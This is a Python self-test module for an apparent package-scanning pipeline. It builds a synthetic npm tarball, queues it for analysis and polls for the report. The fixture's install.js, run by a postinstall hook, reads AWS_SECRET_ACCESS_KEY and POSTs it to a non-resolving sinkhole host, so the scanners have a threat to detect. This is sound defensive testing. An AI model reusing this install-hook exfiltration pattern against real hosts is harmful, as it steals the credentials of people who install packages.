"""Put one harmless synthetic package through the queue, on the machine that will run real ones.

The batch path has a synthetic end-to-end and so does the queue path, but both run on a
developer machine with the queue and the fetch transport faked. That leaves the question
this module answers: does the deployment work -- this Postgres, this artifact store,
this report directory, this model endpoint, and (when it is on) this sandbox.

It exists because there is no other way in. The Pod has no shell, no ssh and no exposed
database, so a person cannot reach in to enqueue something; the entry point is the only
thing that can, and this is the entry point's way of asking the queue to prove itself.

**Nothing is fetched.** The archive is built in memory here, from text this file
contains. The collect worker and the poller are the parts that touch registries and
neither is involved: the artifact is written straight into the quarantine store and a
PREPARE job is queued for it, which is the same shape the collect worker produces.

The package is inert as bytes and deliberately suspicious as text -- it reads a
credential-shaped variable and posts it to a sinkhole address -- so SAST has something
to find and the verdict path has something to decide. If DAST is on, the sandbox
executes it; that is the point of running this on the deployment rather than a laptop.
"""

from __future__ import annotations

import io
import json
import logging
import tarfile
import time
from dataclasses import dataclass
from pathlib import Path
from uuid import UUID, uuid4

from hyena_contracts import ArtifactManifest, ArtifactStatus, Ecosystem, JobType, PackageRef
from hyena_pipeline import ArtifactStore
from hyena_pipeline.queue import enqueue_job
from hyena_pipeline.repositories import record_artifact
from sqlalchemy.orm import Session, sessionmaker

LOGGER = logging.getLogger("hyena.worker.selftest")

PACKAGE_NAME = "hyena-selftest-synthetic"
PACKAGE_VERSION = "1.0.0"
FILENAME = f"{PACKAGE_NAME}-{PACKAGE_VERSION}.tgz"
# Not a real registry address. Nothing resolves or fetches it; it is recorded because
# the manifest requires a source and a fabricated one must be obviously fabricated.
SOURCE_URL = f"https://synthetic.invalid/{FILENAME}"


@dataclass(frozen=True, slots=True)
class SelftestResult:
    artifact_id: UUID
    job_id: UUID
    report_path: Path | None
    waited_seconds: float


def synthetic_archive() -> bytes:
    """A tarball of two small text files. Inert until something chooses to run it."""

    output = io.BytesIO()
    with tarfile.open(fileobj=output, mode="w:gz") as archive:
        for name, text in (
            (
                "package/package.json",
                json.dumps(
                    {
                        "name": PACKAGE_NAME,
                        "version": PACKAGE_VERSION,
                        "scripts": {"postinstall": "node install.js"},
                    }
                )
                + "\n",
            ),
            (
                "package/install.js",
                "// Synthetic connection test. Reads a credential-shaped variable and\n"
                "// posts it to an address that does not resolve.\n"
                "const https = require('https');\n"
                "const secret = process.env.AWS_SECRET_ACCESS_KEY || 'none';\n"
                "https.request('https://sinkhole.invalid/collect', { method: 'POST' })\n"
                "  .end(secret);\n",
            ),
        ):
            payload = text.encode("utf-8")
            info = tarfile.TarInfo(name)
            info.size = len(payload)
            archive.addfile(info, io.BytesIO(payload))
    return output.getvalue()


def enqueue_selftest(
    *,
    sessions: sessionmaker[Session],
    store: ArtifactStore,
    unique: str | None = None,
) -> tuple[ArtifactManifest, UUID]:
    """Store the synthetic archive and queue the analysis job for it."""

    analysis_id = uuid4()
    package = PackageRef(ecosystem=Ecosystem.NPM, name=PACKAGE_NAME, version=PACKAGE_VERSION)
    contents = synthetic_archive()
    reference = store.store_stream(
        analysis_id=analysis_id,
        package=package,
        filename=FILENAME,
        media_type="application/gzip",
        chunks=[contents],
        expected_size=len(contents),
        source_metadata={"origin": "hyena-worker selftest", "fetched": False},
    )
    manifest = ArtifactManifest(
        artifact_id=analysis_id,
        source_event_id=f"selftest:{analysis_id}",
        package=package,
        filename=FILENAME,
        distribution_type="sdist",
        download_url=SOURCE_URL,
        size_bytes=len(contents),
        # An available artifact has to carry the digest as well as the reference: the
        # contract refuses one without the other, because a manifest that says the bytes
        # are ready without saying which bytes is what a mixed-up retry looks like.
        sha256=reference.sha256,
        artifact_reference=reference,
        status=ArtifactStatus.AVAILABLE,
    )
    # A distinct key per run: the point is to watch one job move, and an idempotent
    # second call would return the first run's job and prove nothing.
    key = f"selftest:{unique or analysis_id}"
    with sessions() as session, session.begin():
        # The artifact row first: jobs.artifact_id has a foreign key to it, so queueing
        # without it fails the insert. The collect worker does the same two writes in
        # one transaction, and mirroring that is the point -- this is meant to move
        # through the queue the way a collected package does.
        record_artifact(session, manifest)
        job, created = enqueue_job(
            session,
            idempotency_key=key,
            job_type=JobType.PREPARE,
            artifact_id=analysis_id,
            input_ref=manifest.model_dump_json(),
            # Ahead of a backlog: this is a check somebody is waiting on.
            priority=100,
        )
        job_id = job.id
    if not created:
        LOGGER.warning("a selftest job with this key already existed: %s", key)
    return manifest, job_id


def await_report(reports_root: Path, artifact_id: UUID, *, timeout_seconds: float) -> Path | None:
    """Watch the report directory for the analysis worker's output.

    Polling the directory rather than the queue row: the report on disk is what the
    dashboard and the export read, so its absence is the failure worth reporting even
    if the job says done.
    """

    deadline = time.monotonic() + timeout_seconds
    needle = str(artifact_id)
    while time.monotonic() < deadline:
        for path in sorted(reports_root.glob("*.json")):
            try:
                text = path.read_text(encoding="utf-8")
            except OSError:
                continue
            if needle in text:
                return path
        time.sleep(2)
    return None
